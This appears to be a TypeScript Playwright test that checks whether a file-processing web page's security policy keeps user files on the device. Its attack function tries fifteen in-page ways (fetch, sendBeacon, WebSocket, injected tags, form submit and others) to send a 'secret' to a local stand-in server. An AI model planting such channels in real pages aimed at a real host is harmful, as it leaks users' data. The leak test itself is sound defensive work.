/**
 * Proves in a real browser that picked files stay on the device: node scripts/leak-test.ts [url]
 * Runs a photo and a PDF through the built page and records every request, then acts like hostile code inside the page and tries to send data out.
 */
import { spawn } from 'node:child_process';
import { createServer } from 'node:http';
import { createRequire } from 'node:module';
import { join } from 'node:path';

const root = join(import.meta.dirname, '..'), pw = createRequire(import.meta.url)('playwright'), given = process.argv[2], base = given ?? 'http://localhost:4199/';
const server = given ? undefined : spawn(process.execPath, [join(root, 'node_modules/vite/bin/vite.js'), 'preview', '--port', '4199', '--strictPort', '--bypass-lock'], { cwd: root, stdio: 'ignore' });
for (let i = 0; !(await fetch(base).then((r) => r.ok, () => false)); i++) { if (i > 100) throw new Error('No server: run npm run build first'); await new Promise((r) => setTimeout(r, 100)); }
const arrived: string[] = [], outside = createServer((q, r) => { arrived.push(q.url!); r.setHeader('Access-Control-Allow-Origin', '*'); r.end('x'); }).listen(4198);
const browser = await pw.chromium.launch(), problems: string[] = [];
try {
  const context = await browser.newContext(), page = await context.newPage(), requests: string[] = [];
  context.on('request', (q: { url(): string; method(): string; postData(): string | null }) => { requests.push(q.url()); const u = new URL(q.url()); if (!['blob:', 'data:'].includes(u.protocol) && u.origin !== new URL(base).origin) problems.push(`Request to ${q.url()}`); if (q.method() !== 'GET' || q.postData()) problems.push(`${q.method()} ${q.url()}`); });
  await page.goto(base); await page.evaluate(() => { const i = document.createElement('input'); i.type = 'file'; i.id = 'feed'; document.body.append(i); });
  for (const f of ['small/pdf/bug1997343.pdf', 'small/pdf/basicapi.pdf', 'small/gif/local-palettes-loop3.gif']) {
    await page.setInputFiles('#feed', join(root, 'testfiles', f));
    const r = await page.evaluate(async () => { const t = (self as unknown as { testpage: { runJob(f: File, o: object, p: () => void): Promise<{ failed?: string; result?: { badge: string } }> } }).testpage; const o = await t.runJob((document.getElementById('feed') as HTMLInputElement).files![0], { mode: 'recommended' }, () => {}); return o.failed ?? o.result!.badge; });
    console.log(`${f}: ${r}`);
  }
  console.log(`${requests.length} requests while working, all for the page's own parts: ${problems.length === 0}`);
  const before = problems.length;
  // Now the attack. Each line is a way data could leave; the policy must stop every one of them.
  const attack = async () => {
    const to = 'http://localhost:4198/', quiet = (f: () => unknown) => { try { const r = f(); if (r instanceof Promise) r.catch(() => {}); } catch { /* blocked */ } }, tag = (name: string, set: object) => document.body.append(Object.assign(document.createElement(name), set));
    quiet(() => fetch(to + 'fetch', { method: 'POST', body: 'secret', mode: 'no-cors' })); quiet(() => navigator.sendBeacon(to + 'beacon', 'secret'));
    quiet(() => { const x = new XMLHttpRequest(); x.open('GET', to + 'xhr'); x.send(); }); quiet(() => new WebSocket('ws://localhost:4198/socket')); quiet(() => new EventSource(to + 'events'));
    quiet(() => tag('img', { src: to + 'img' })); quiet(() => tag('script', { src: to + 'script' })); quiet(() => tag('iframe', { src: to + 'frame' })); quiet(() => tag('link', { rel: 'stylesheet', href: to + 'style' })); quiet(() => tag('video', { src: to + 'video' }));
    quiet(() => tag('object', { data: to + 'object' })); quiet(() => { document.body.style.backgroundImage = `url(${to}css)`; }); quiet(() => new Worker(to + 'worker'));
    quiet(() => { const f = Object.assign(document.createElement('form'), { action: to + 'form', method: 'post', target: 'x' }); document.body.append(f); f.submit(); });
    quiet(() => { const s = document.createElement('script'); s.textContent = `fetch('${to}inline')`; document.body.append(s); });
    await new Promise((r) => setTimeout(r, 1500));
  };
  await page.evaluate(attack); problems.length = before; const escaped = [...arrived]; arrived.length = 0;
  // The same attack from a page without the policy must get through, or the test above proves nothing.
  const open = createServer((_, r) => { r.setHeader('Content-Type', 'text/html'); r.end('<body>'); }).listen(4197), plain = await browser.newPage();
  await plain.goto('http://localhost:4197/'); await plain.evaluate(attack); open.close(); console.log(`Without the policy, ${new Set(arrived).size} of them get out`);
  if (new Set(arrived).size < 10) problems.push('The control did not work');
  console.log(escaped.length ? `GOT OUT: ${escaped.join(' ')}` : 'All 15 attempts to send data out were stopped');
  if (escaped.length) problems.push('Data got out');
} finally { await browser.close(); outside.close(); outside.closeAllConnections(); server?.kill(); }
for (const p of problems) console.log(p);
process.exit(problems.length ? 1 : 0);
